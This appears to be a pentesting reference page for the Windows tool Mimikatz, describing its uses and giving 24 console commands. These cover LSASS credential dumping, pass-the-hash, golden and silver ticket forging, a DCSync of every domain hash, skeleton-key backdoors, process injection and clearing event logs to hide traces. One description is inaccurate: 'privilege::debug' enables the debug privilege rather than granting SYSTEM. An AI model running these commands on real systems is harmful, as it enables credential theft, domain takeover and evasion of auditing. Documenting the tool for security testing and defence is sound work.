# Mimikatz

**Mimikatz** is an **open-source** post-exploitation tool designed for Windows operating systems that extracts plaintext passwords, hashes, PIN codes, and Kerberos tickets from memory. Created by Benjamin Delpy, Mimikatz has become one of the most powerful and widely used tools for demonstrating Windows security weaknesses and performing credential theft attacks. It is essential for penetration testers assessing Windows environments and Active Directory security.

**Here are the primary uses of Mimikatz:**

* **Credential Extraction:**
  Mimikatz extracts plaintext passwords, NTLM hashes, and other credentials from the Local Security Authority Subsystem Service (LSASS) process memory. This capability demonstrates the risk of storing credentials in memory and is critical for post-exploitation activities.
* **Pass-the-Hash Attacks:**
  The tool enables pass-the-hash attacks by extracting NTLM hashes and injecting them into new sessions, allowing authentication without knowing plaintext passwords. This technique is fundamental for lateral movement in Windows networks.
* **Kerberos Ticket Manipulation:**
  Mimikatz can extract, forge, and inject Kerberos tickets including TGTs (Ticket Granting Tickets) and service tickets. This enables pass-the-ticket attacks and persistence through golden and silver ticket creation.
* **Golden Ticket Creation:**
  The tool creates golden tickets using the krbtgt account hash, providing complete domain access and persistent backdoor capabilities. Golden tickets can remain valid even after password resets.
* **DCSync Attacks:**
  Mimikatz performs DCSync attacks to extract password hashes from domain controllers by impersonating a domain controller, eliminating the need for direct access to DC systems.
* **Privilege Escalation:**
  The tool includes various privilege escalation techniques and can bypass Windows security features, enabling administrators to test security controls and demonstrate exploitation paths.

## Core Features

* LSASS Memory Dumping
* Plaintext Password Extraction
* NTLM Hash Extraction
* Kerberos Ticket Extraction
* Pass-the-Hash Support
* Pass-the-Ticket Support
* Golden Ticket Creation
* Silver Ticket Creation
* DCSync Attack
* Skeleton Key Attack
* Credential Manager Extraction
* DPAPI Decryption
* Token Manipulation
* Privilege Escalation

## Data sources

* LSASS Process Memory
* Windows Credential Manager
* Kerberos Tickets (Memory)
* LSA Secrets
* SAM Database
* NTDS.dit (via DCSync)
* Active Directory
* Windows Registry
* Memory Dumps
* Cached Credentials

## Common Mimikatz Commands
### 1. Display Mimikatz Version
* This command displays the current version of Mimikatz and basic system information.

```
mimikatz # version
```

### 2. Elevate Privileges

* This command attempts to elevate privileges to SYSTEM level, required for many credential extraction operations.

```
mimikatz # privilege::debug
```

### 3. Extract All Credentials

* This command extracts all available credentials from LSASS memory including plaintext passwords, hashes, and Kerberos tickets.

```
mimikatz # sekurlsa::logonpasswords
```

### 4. Dump LSASS Process

* This command creates a dump of the LSASS process for offline analysis, useful when direct execution is restricted.

```
mimikatz # sekurlsa::minidump lsass.dmp
```

### 5. Extract Kerberos Tickets

* This command extracts all Kerberos tickets from memory, including TGTs and service tickets for pass-the-ticket attacks.

```
mimikatz # sekurlsa::tickets
```

### 6. Export Kerberos Tickets

* This command exports Kerberos tickets to files for later use or analysis on different systems.

```
mimikatz # sekurlsa::tickets /export
```

### 7. Pass-the-Hash

* This command performs pass-the-hash by creating a new process with specified NTLM hash, enabling authentication without plaintext passwords.

```
mimikatz # sekurlsa::pth /user:<username> /domain:<domain> /ntlm:<hash> /run:cmd.exe
```

### 8. Pass-the-Ticket

* This command injects a Kerberos ticket into the current session, enabling access to resources using stolen tickets.

```
mimikatz # kerberos::ptt <ticket_file>
```

### 9. Create Golden Ticket

* This command creates a golden ticket using the krbtgt hash, providing persistent domain admin access.

```
mimikatz # kerberos::golden /user:<username> /domain:<domain> /sid:<domain_sid> /krbtgt:<krbtgt_hash> /id:500
```

### 10. Create Silver Ticket

* This command creates a silver ticket for accessing specific services without contacting the domain controller.

```
mimikatz # kerberos::golden /user:<username> /domain:<domain> /sid:<domain_sid> /target:<target> /service:<service> /rc4:<service_hash>
```

### 11. DCSync Attack

* This command performs DCSync to extract password hashes from Active Directory by impersonating a domain controller.

```
mimikatz # lsadump::dcsync /user:<domain>\<username>
```

### 12. DCSync All Users
* This command extracts password hashes for all domain users using DCSync, providing complete credential access.

```
mimikatz # lsadump::dcsync /domain:<domain> /all /csv
```

### 13. Dump SAM Database

* This command dumps the local SAM database containing local user account hashes.

```
mimikatz # lsadump::sam
```

### 14. Dump LSA Secrets

* This command extracts LSA secrets including service account credentials and cached domain credentials.

```
mimikatz # lsadump::secrets
```

### 15. Skeleton Key Attack

* This command injects a skeleton key into domain controller memory, creating a backdoor password for all accounts.

```
mimikatz # misc::skeleton
```

### 16. Extract Credential Manager

* This command extracts credentials stored in Windows Credential Manager, revealing saved passwords.

```
mimikatz # vault::list
```

### 17. DPAPI Decryption

* This command decrypts DPAPI-protected data including saved passwords and certificates.

```
mimikatz # dpapi::cred /in:<credential_file>
```

### 18. Token Elevation

* This command manipulates Windows access tokens to impersonate other users or elevate privileges.

```
mimikatz # token::elevate
```

### 19. List Available Tokens

* This command lists all available access tokens in the system for potential impersonation.

```
mimikatz # token::list
```

### 20. Inject into Process

* This command injects Mimikatz into a remote process for stealth and privilege escalation.

```
mimikatz # process::inject /pid:<pid>
```

### 21. Clear Event Logs

* This command clears Windows event logs to remove traces of Mimikatz execution and credential theft.

```
mimikatz # event::clear
```

### 22. Dump Kerberos Keys

* This command extracts Kerberos encryption keys from memory for offline cracking or ticket creation.

```
mimikatz # sekurlsa::ekeys
```

### 23. Export to File
* This command redirects all Mimikatz output to a specified file for documentation or later analysis.

```
mimikatz # log <output_file>
```

### 24. Exit Mimikatz
* This command exits the Mimikatz interactive console.

```
mimikatz # exit
```